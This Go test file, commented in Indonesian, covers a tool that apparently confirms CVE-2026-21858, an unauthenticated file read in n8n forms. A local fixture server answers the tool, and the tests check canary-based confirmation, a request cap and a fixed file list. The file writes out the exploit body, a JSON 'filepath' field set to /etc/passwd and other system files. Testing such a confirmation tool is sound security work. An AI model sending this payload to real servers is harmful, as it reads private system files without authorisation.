package tools

// Test n8n_form_file_read (CVE-2026-21858): fixture adalah "n8n mini" di
// atas httptest yang meniru jalur rentan — formTrigger/formWebhook
// memanggil prepareFormReturnItem()/copyBinaryFile() pada req.body.files
// TANPA memeriksa Content-Type, sehingga body application/json dengan
// filepath yang dikendalikan klien dibaca dan dikembalikan.
//
// Isi file membawa canary per-run yang TIDAK PERNAH ada di request —
// server yang meng-echo payload tidak bisa memproduksinya.
//
// Yang dikunci: konfirmasi diferensial (kontrol negatif filepath-tidak-ada
// tanpa signature → pembacaan file nyata 2xx + signature → verifikasi
// ulang keduanya), penolakan target patched (415), penolakan kontrol yang
// sudah membocorkan signature, penolakan isi file yang salah, penolakan
// halaman HTML/form, penolakan status non-2xx meski isinya benar,
// penolakan hit yang tidak tereproduksi, determinisme 12 run, cap >=
// pass penuh, korpus file tetap (model tidak bisa memilih file), tidak ada
// kredensial/penulisan, dan IPv6.

import (
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"agent1337/internal/registry"
)

// ---------------------------------------------------------------------------
// Fixture: n8n mini
// ---------------------------------------------------------------------------

type n8nTestConfig struct {
	patched         bool // JSON ditolak 415 (>= 1.121.0)
	echoStatic      bool // signature dikembalikan tanpa melihat filepath
	flakyRead       bool // pembacaan pertama berhasil, kedua gagal
	wrongFile       bool // 200 dengan body generik tanpa signature
	htmlForm        bool // POST membalas halaman form (HTML)
	jsonWrapped     bool // isi file dibungkus JSON
	errorContent    bool // 500 dengan isi file yang benar
	recontrolEcho   bool // kontrol negatif ke-2 membocorkan signature
	verifyDrift     bool // pembacaan ulang 2xx + signature, tetapi isi BEDA
	firstStatus500  bool // baca pertama 500 + isi benar; verifikasi 200
	verifyStatus500 bool // baca pertama 200; verifikasi 500 + isi benar
	noForm          bool // GET 404
}

type n8nTestReq struct {
	method      string
	path        string
	contentType string
	filepath    string
	cookies     []string
	auth        string
}

type n8nTestState struct {
	mu       sync.Mutex
	requests []n8nTestReq
	reads    map[string]int // per filepath
	controls int
}

const n8nTestFormHTML = `<html><body><h1>Submit a document</h1>` +
	`<form method="post" enctype="multipart/form-data" action="/form/vulnerable-form">` +
	`<input type="file" name="field-0"></form></body></html>`

func n8nTestHandler(cfg n8nTestConfig, st *n8nTestState, canary string) http.Handler {
	files := map[string]string{
		"/etc/passwd": "root:x:0:0:" + canary + ":/root:/bin/bash\n" +
			"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n",
		"/etc/os-release": "NAME=\"Agent1337\"\nPRETTY_NAME=\"Agent1337 " + canary + "\"\n",
		"/etc/hosts":      "127.0.0.1 localhost " + canary + "\n::1 localhost\n",
		"/etc/hostname":   canary + ".agent1337.test\n",
	}

	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(io.LimitReader(r.Body, 1<<20))
		ct := r.Header.Get("Content-Type")

		var filepathValue string
		if strings.HasPrefix(ct, "application/json") {
			var parsed struct {
				Files map[string]struct {
					Filepath string `json:"filepath"`
				} `json:"files"`
			}
			if json.Unmarshal(body, &parsed) == nil {
				for _, v := range parsed.Files {
					filepathValue = v.Filepath
				}
			}
		}

		var cookies []string
		for _, c := range r.Cookies() {
			cookies = append(cookies, c.Name+"="+c.Value)
		}
		st.mu.Lock()
		st.requests = append(st.requests, n8nTestReq{
			method: r.Method, path: r.URL.Path, contentType: ct,
			filepath: filepathValue, cookies: cookies, auth: r.Header.Get("Authorization"),
		})
		st.mu.Unlock()

		if r.Method == http.MethodGet {
			if cfg.noForm {
				http.NotFound(w, r)
				return
			}
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			fmt.Fprint(w, n8nTestFormHTML)
			return
		}
		if r.Method != http.MethodPost {
			w.WriteHeader(http.StatusMethodNotAllowed)
			return
		}

		// Jalur sah (multipart/form-data): diterima, tidak pernah
		// mengembalikan isi file. Ini yang membuat body JSON berbeda.
		if !strings.HasPrefix(ct, "application/json") {
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprint(w, `{"message":"submitted"}`)
			return
		}

		if cfg.patched {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusUnsupportedMediaType)
			fmt.Fprint(w, `{"message":"Unsupported Media Type"}`)
			return
		}
		if cfg.htmlForm {
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			fmt.Fprint(w, n8nTestFormHTML)
			return
		}
		if cfg.echoStatic {
			w.Header().Set("Content-Type", "application/octet-stream")
			fmt.Fprint(w, files["/etc/passwd"])
			return
		}

		content, known := files[filepathValue]
		if !known {
			if cfg.recontrolEcho {
				st.mu.Lock()
				st.controls++
				n := st.controls
				st.mu.Unlock()
				if n >= 2 {
					w.Header().Set("Content-Type", "application/octet-stream")
					fmt.Fprint(w, files["/etc/passwd"])
					return
				}
			}
			// n8n asli: copyBinaryFile melempar ENOENT → respons error.
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusInternalServerError)
			fmt.Fprintf(w, `{"message":"ENOENT: no such file or directory, open '%s'"}`, filepathValue)
			return
		}

		if cfg.firstStatus500 || cfg.verifyStatus500 {
			st.mu.Lock()
			if st.reads == nil {
				st.reads = map[string]int{}
			}
			st.reads[filepathValue]++
			n := st.reads[filepathValue]
			st.mu.Unlock()
			// Status non-2xx DENGAN isi file yang benar: hanya gerbang
			// status yang bisa menolak, karena signature lolos.
			if (cfg.firstStatus500 && n == 1) || (cfg.verifyStatus500 && n == 2) {
				w.Header().Set("Content-Type", "application/octet-stream")
				w.WriteHeader(http.StatusInternalServerError)
				fmt.Fprint(w, content)
				return
			}
		}

		if cfg.flakyRead {
			st.mu.Lock()
			if st.reads == nil {
				st.reads = map[string]int{}
			}
			st.reads[filepathValue]++
			n := st.reads[filepathValue]
			st.mu.Unlock()
			if n > 1 {
				w.Header().Set("Content-Type", "application/json")
				w.WriteHeader(http.StatusInternalServerError)
				fmt.Fprint(w, `{"message":"read failed"}`)
				return
			}
		}

		if cfg.verifyDrift {
			st.mu.Lock()
			if st.reads == nil {
				st.reads = map[string]int{}
			}
			st.reads[filepathValue]++
			n := st.reads[filepathValue]
			st.mu.Unlock()
			if n > 1 {
				// Masih 2xx dan masih ber-signature, tetapi isinya BEDA:
				// hanya kesetaraan isi yang bisa menolak.
				content = strings.Replace(content, canary, "drifted-content", 1)
			}
		}

		if cfg.wrongFile {
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprint(w, `{"message":"ok"}`)
			return
		}
		if cfg.errorContent {
			w.Header().Set("Content-Type", "text/plain; charset=utf-8")
			w.WriteHeader(http.StatusInternalServerError)
			fmt.Fprint(w, content)
			return
		}
		if cfg.jsonWrapped {
			w.Header().Set("Content-Type", "application/json")
			raw, _ := json.Marshal(map[string]any{"data": map[string]any{"content": content}})
			w.Write(raw)
			return
		}
		w.Header().Set("Content-Type", "application/octet-stream")
		fmt.Fprint(w, content)
	})
}

// n8nTestRun menjalankan tool terhadap fixture. Canary dikembalikan
// supaya test bisa membuktikan bahwa yang terbaca adalah ISI FILE.
func n8nTestRun(t *testing.T, cfg n8nTestConfig) (registry.Output, *n8nTestState, *collectEmitter, string, string) {
	t.Helper()
	canary := exploitToken()
	st := &n8nTestState{}
	srv := httptest.NewServer(n8nTestHandler(cfg, st, canary))
	t.Cleanup(srv.Close)
	out, dir, em := exploitRun(t, N8NFormFileRead(), map[string]any{
		"targets": []string{srv.URL + "/form/vulnerable-form"}, "timeout_ms": int64(5000),
	})
	return out, st, em, dir, canary
}

// ---------------------------------------------------------------------------
// Konfirmasi
// ---------------------------------------------------------------------------

func TestN8NConfirmed(t *testing.T) {
	out, st, em, dir, canary := n8nTestRun(t, n8nTestConfig{})

	if em.counter["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (counter=%v)", em.counter["confirmed"], em.counter)
	}
	if em.counter["file_read"] != 1 {
		t.Fatalf("file_read = %d, ingin 1", em.counter["file_read"])
	}
	if em.counter["control_closed"] != 1 {
		t.Fatalf("control_closed = %d, ingin 1", em.counter["control_closed"])
	}

	var confirmed, read registry.Row
	for _, r := range em.rows {
		switch r.State {
		case "confirmed":
			confirmed = r
		case "file_read":
			read = r
		}
	}
	if confirmed.State == "" || read.State == "" {
		t.Fatalf("rows tidak lengkap: %+v", em.rows)
	}
	if !strings.Contains(confirmed.Detail, "/etc/passwd") || !strings.Contains(confirmed.Detail, "tanpa autentikasi") {
		t.Fatalf("detail konfirmasi tidak informatif: %q", confirmed.Detail)
	}
	// Canary hanya ada di ISI FILE, bukan di request.
	if !strings.Contains(read.Detail, canary) {
		t.Fatalf("isi file tidak memuat canary per-run: %q", read.Detail)
	}
	if !strings.Contains(read.Detail, "root:x:0:0:") {
		t.Fatalf("isi file tidak memuat signature passwd: %q", read.Detail)
	}

	if len(out.Artifacts) != 1 {
		t.Fatalf("artifact = %d, ingin 1", len(out.Artifacts))
	}
	line := readFileString(t, filepath.Join(dir, "n8n_form_file_read.jsonl"))
	if !strings.Contains(line, `"state":"confirmed"`) || !strings.Contains(line, `"file":"/etc/passwd"`) {
		t.Fatalf("jsonl tidak memuat hasil konfirmasi: %s", line)
	}
	if !strings.Contains(line, canary) {
		t.Fatalf("jsonl tidak memuat canary dari isi file: %s", line)
	}

	// GET indikator dan POST JSON dengan kontrol negatif + pembacaan.
	sawGet, sawControl, sawRead := false, false, false
	for _, r := range st.requests {
		if r.method == "GET" {
			sawGet = true
		}
		if r.method == "POST" && strings.HasPrefix(r.filepath, "/agent1337-") {
			sawControl = true
		}
		if r.method == "POST" && r.filepath == "/etc/passwd" {
			sawRead = true
		}
	}
	if !sawGet || !sawControl || !sawRead {
		t.Fatalf("trafik tidak lengkap: %+v", st.requests)
	}
}

func TestN8NPatchedRejected(t *testing.T) {
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{patched: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("target patched dilaporkan confirmed (counter=%v)", em.counter)
	}
	if len(em.rows) != 0 {
		t.Fatalf("target patched menghasilkan rows: %+v", em.rows)
	}
}

func TestN8NControlExposedNotClaimed(t *testing.T) {
	// Body JSON tidak menggerakkan pembacaan: respons sama untuk filepath
	// apa pun. Itu bukan bukti CVE ini.
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{echoStatic: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("respons statis dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["control_exposed"] == 0 {
		t.Fatalf("control_exposed tidak dihitung (counter=%v)", em.counter)
	}
}

func TestN8NWrongFileNotConfirmed(t *testing.T) {
	// 200 tetapi isi bukan file yang diminta: signature harus menolak.
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{wrongFile: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("isi file yang salah dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestN8NHTMLFormNotConfirmed(t *testing.T) {
	// POST membalas halaman form (200 HTML), bukan isi file.
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{htmlForm: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("halaman form dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestN8NErrorStatusWithContentRejected(t *testing.T) {
	// Isi file benar tetapi status 500: bukan pembacaan yang berhasil.
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{errorContent: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("status non-2xx dengan isi file dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestN8NFlakyHitNotConfirmed(t *testing.T) {
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{flakyRead: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("hit yang tidak tereproduksi dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["unverified_hits"] == 0 {
		t.Fatalf("unverified_hits tidak dihitung (counter=%v)", em.counter)
	}
}

func TestN8NRecontrolLeakNotConfirmed(t *testing.T) {
	// Kontrol negatif awal bersih, tetapi kontrol ulang membocorkan
	// signature — respons tidak dapat dipercaya.
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{recontrolEcho: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("kontrol ulang yang bocor dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["unverified_hits"] == 0 {
		t.Fatalf("unverified_hits tidak dihitung (counter=%v)", em.counter)
	}
}

func TestN8NFirstReadStatusGate(t *testing.T) {
	// Baca pertama 500 dengan isi yang benar, verifikasi 200. Tanpa
	// gerbang status, pembacaan yang GAGAL akan diklaim berhasil.
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{firstStatus500: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("baca pertama non-2xx dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestN8NVerifyStatusGate(t *testing.T) {
	// Baca pertama 200, verifikasi 500 dengan isi yang benar. Hanya
	// gerbang status verifikasi yang bisa menolak.
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{verifyStatus500: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("verifikasi non-2xx dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestN8NVerifyDriftNotConfirmed(t *testing.T) {
	// Pembacaan ulang 2xx dan masih ber-signature, tetapi isinya berbeda:
	// hanya kesetaraan isi yang bisa menolak.
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{verifyDrift: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("isi yang berubah antar-baca dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["unverified_hits"] == 0 {
		t.Fatalf("unverified_hits tidak dihitung (counter=%v)", em.counter)
	}
}

func TestN8NJSONWrappedConfirmed(t *testing.T) {
	// Isi file dibungkus JSON tetap bukti pembacaan: body diurai dan
	// setiap string diperiksa, tanpa melonggarkan signature.
	_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{jsonWrapped: true})
	if em.counter["confirmed"] != 1 {
		t.Fatalf("isi terbungkus JSON tidak dikonfirmasi (counter=%v)", em.counter)
	}
}

func TestN8NNoFormIndicatorStillConfirmsOnRealRead(t *testing.T) {
	// GET 404 hanya berarti indikator form tidak terlihat. Konfirmasi
	// tetap berdiri di atas bukti sebenarnya (isi file + kontrol negatif),
	// bukan di atas bentuk halaman.
	_, _, em, _, canary := n8nTestRun(t, n8nTestConfig{noForm: true})
	if em.counter["form_endpoint"] != 0 {
		t.Fatalf("form_endpoint = %d, ingin 0", em.counter["form_endpoint"])
	}
	if em.counter["confirmed"] != 1 {
		t.Fatalf("pembacaan nyata tidak dikonfirmasi (counter=%v)", em.counter)
	}
	for _, r := range em.rows {
		if r.State == "file_read" && !strings.Contains(r.Detail, canary) {
			t.Fatalf("konfirmasi tanpa canary isi file: %q", r.Detail)
		}
	}
}

// ---------------------------------------------------------------------------
// Determinisme, cap, korpus, keamanan
// ---------------------------------------------------------------------------

func TestN8NDeterministicAcrossRuns(t *testing.T) {
	type sig struct {
		confirmed int64
		file      string
		rows      int
	}
	var first sig
	for i := 0; i < 12; i++ {
		_, _, em, _, _ := n8nTestRun(t, n8nTestConfig{})
		var confirmed registry.Row
		for _, r := range em.rows {
			if r.State == "confirmed" {
				confirmed = r
			}
		}
		got := sig{
			confirmed: em.counter["confirmed"],
			file:      confirmed.Detail,
			rows:      len(em.rows),
		}
		if i == 0 {
			first = got
			continue
		}
		if got.confirmed != first.confirmed || got.rows != first.rows || got.file != first.file {
			t.Fatalf("run %d tidak deterministik:\n got=%+v\nwant=%+v", i, got, first)
		}
	}
}

func TestN8NCapCoversFullPass(t *testing.T) {
	// GET form + kontrol negatif + tiap file dibaca + verifikasi
	// (baca ulang + kontrol ulang).
	want := 1 + 1 + len(n8nFiles) + 2
	if n8nMaxReqPerTarget < want {
		t.Fatalf("cap %d < biaya pass penuh %d", n8nMaxReqPerTarget, want)
	}
}

func TestN8NRespectsCap(t *testing.T) {
	_, st, _, _, _ := n8nTestRun(t, n8nTestConfig{})
	st.mu.Lock()
	n := len(st.requests)
	st.mu.Unlock()
	if n > n8nMaxReqPerTarget {
		t.Fatalf("request %d melebihi cap %d", n, n8nMaxReqPerTarget)
	}
}

func TestN8NOnlyFixedCorpus(t *testing.T) {
	// Model hanya memilih endpoint; file SELALU dari korpus tetap atau
	// kontrol negatif ber-canary. Tidak ada jalur ke database/config/
	// kunci enkripsi n8n.
	_, st, _, _, _ := n8nTestRun(t, n8nTestConfig{})
	allowed := map[string]bool{}
	for _, f := range n8nFiles {
		allowed[f.path] = true
	}
	st.mu.Lock()
	defer st.mu.Unlock()
	for _, r := range st.requests {
		if r.method != "POST" {
			continue
		}
		if allowed[r.filepath] {
			continue
		}
		if strings.HasPrefix(r.filepath, "/agent1337-") && strings.HasSuffix(r.filepath, ".nope") {
			continue
		}
		t.Fatalf("filepath di luar korpus tetap: %q", r.filepath)
	}
}

func TestN8NDoesNotSendCredentialsOrWrite(t *testing.T) {
	_, st, _, _, _ := n8nTestRun(t, n8nTestConfig{})
	st.mu.Lock()
	defer st.mu.Unlock()
	for _, r := range st.requests {
		if r.method != "GET" && r.method != "POST" {
			t.Fatalf("metode tidak diizinkan: %s", r.method)
		}
		if len(r.cookies) != 0 {
			t.Fatalf("tool mengirim cookie: %v", r.cookies)
		}
		if r.auth != "" {
			t.Fatalf("tool mengirim Authorization: %q", r.auth)
		}
		if r.method == "POST" && !strings.HasPrefix(r.contentType, "application/json") {
			t.Fatalf("POST bukan application/json: %q", r.contentType)
		}
	}
}

func TestN8NMissingTarget(t *testing.T) {
	_, err := N8NFormFileRead().Run(testCtx(), registry.Input{
		Params: map[string]any{}, Workdir: t.TempDir(),
	}, &nopEmitter{})
	if err == nil {
		t.Fatal("targets kosong harus error")
	}
}

func TestN8NIPv6Target(t *testing.T) {
	canary := exploitToken()
	st := &n8nTestState{}
	l := startV6Server(t, n8nTestHandler(n8nTestConfig{}, st, canary))
	_, port, _ := net.SplitHostPort(l.Addr().String())

	out, _, em := exploitRun(t, N8NFormFileRead(), map[string]any{
		"targets": []string{"http://[::1]:" + port + "/form/vulnerable-form"}, "timeout_ms": int64(5000),
	})
	if em.counter["confirmed"] != 1 {
		t.Fatalf("IPv6 tidak dikonfirmasi: counter=%v (err=%v)", em.counter, out.Summary.Status)
	}
}

// ---------------------------------------------------------------------------
// Unit: body, signature, endpoint, preview
// ---------------------------------------------------------------------------

func TestN8NFormBodyFixedShape(t *testing.T) {
	a := n8nFormBody("/etc/passwd")
	b := n8nFormBody("/etc/hostname")
	if string(a) == string(b) {
		t.Fatal("filepath harus ikut berubah")
	}

	var parsed struct {
		Data  map[string]any `json:"data"`
		Files map[string]struct {
			Filepath         string `json:"filepath"`
			OriginalFilename string `json:"originalFilename"`
			Mimetype         string `json:"mimetype"`
			Size             int    `json:"size"`
		} `json:"files"`
	}
	if err := json.Unmarshal(a, &parsed); err != nil {
		t.Fatalf("body bukan JSON valid: %v", err)
	}
	f, ok := parsed.Files["file1"]
	if !ok {
		t.Fatalf("key file1 tidak ada: %s", a)
	}
	if f.Filepath != "/etc/passwd" || f.OriginalFilename != "probe.bin" ||
		f.Mimetype != "application/octet-stream" || f.Size != 1 {
		t.Fatalf("bentuk body tidak tetap: %+v", f)
	}
	if len(parsed.Files) != 1 || len(parsed.Data) != 0 {
		t.Fatalf("body memuat field tambahan: %s", a)
	}
}

func TestN8NFileContentSignatures(t *testing.T) {
	good := map[string]string{
		"/etc/passwd":     "root:x:0:0:root:/root:/bin/bash\n",
		"/etc/os-release": "NAME=\"x\"\nPRETTY_NAME=\"x\"\n",
		"/etc/hosts":      "127.0.0.1 localhost\n::1 localhost\n",
		"/etc/hostname":   "a1b2c3d4e5f6\n",
	}
	junk := []string{
		`{"message":"Unsupported Media Type"}`,
		`{"message":"ENOENT: no such file or directory"}`,
		`<html><body>403 Forbidden</body></html>`,
		"",
	}
	for _, f := range n8nFiles {
		if _, ok := n8nFileContent(good[f.path], f); !ok {
			t.Fatalf("%s: isi sah ditolak", f.path)
		}
		for _, j := range junk {
			if _, ok := n8nFileContent(j, f); ok {
				t.Fatalf("%s: junk diterima: %q", f.path, j)
			}
		}
	}
	// Hostname harus menolak token acak pendek/non-hex.
	if _, ok := n8nFileContent("Forbidden", n8nFiles[3]); ok {
		t.Fatal("hostname menerima 'Forbidden'")
	}
}

func TestN8NFileContentJSONWrapped(t *testing.T) {
	body := `{"data":{"content":"root:x:0:0:root:\/root:\/bin\/bash\n"}}`
	if _, ok := n8nFileContent(body, n8nFiles[0]); !ok {
		t.Fatal("isi passwd terbungkus JSON ditolak")
	}
	if !n8nMatchesAny(body) {
		t.Fatal("n8nMatchesAny harus mendeteksi signature terbungkus JSON")
	}
}

func TestN8NMatchesAnyNegativeControl(t *testing.T) {
	// Bentuk respons error nyata untuk filepath yang tidak ada.
	body := `{"message":"ENOENT: no such file or directory, open '/agent1337-abc.nope'"}`
	if n8nMatchesAny(body) {
		t.Fatalf("respons ENOENT dianggap memuat signature: %q", body)
	}
}

func TestN8NEndpoint(t *testing.T) {
	cases := map[string]string{
		"http://h:5678/form/vulnerable-form": "http://h:5678/form/vulnerable-form",
		"https://h/form/x":                   "https://h/form/x",
		"http://[::1]:5678/form/x":           "http://[::1]:5678/form/x",
		"HTTP://H:5678/form/x#frag":          "http://H:5678/form/x",
	}
	for in, want := range cases {
		got, err := n8nEndpoint(in)
		if err != nil {
			t.Fatalf("%q: %v", in, err)
		}
		if got != want {
			t.Fatalf("%q → %q, ingin %q", in, got, want)
		}
	}
	for _, bad := range []string{"not a url", "ftp://h/x", "/form/x", ""} {
		if _, err := n8nEndpoint(bad); err == nil {
			t.Fatalf("%q harus error", bad)
		}
	}
}

func TestN8NPreviewTruncated(t *testing.T) {
	long := strings.Repeat("a", n8nPreviewLen+100)
	got := n8nPreview(long)
	if len(got) > n8nPreviewLen {
		t.Fatalf("preview %d > %d", len(got), n8nPreviewLen)
	}
}

func TestN8NLooksLikeForm(t *testing.T) {
	if !n8nLooksLikeForm(n8nProbe{status: 200, body: "<form></form>"}) {
		t.Fatal("HTML form harus dikenali")
	}
	if n8nLooksLikeForm(n8nProbe{status: 404, body: "<form></form>"}) {
		t.Fatal("404 bukan form")
	}
	if n8nLooksLikeForm(n8nProbe{status: 200, body: `{"message":"ok"}`}) {
		t.Fatal("JSON bukan form")
	}
}
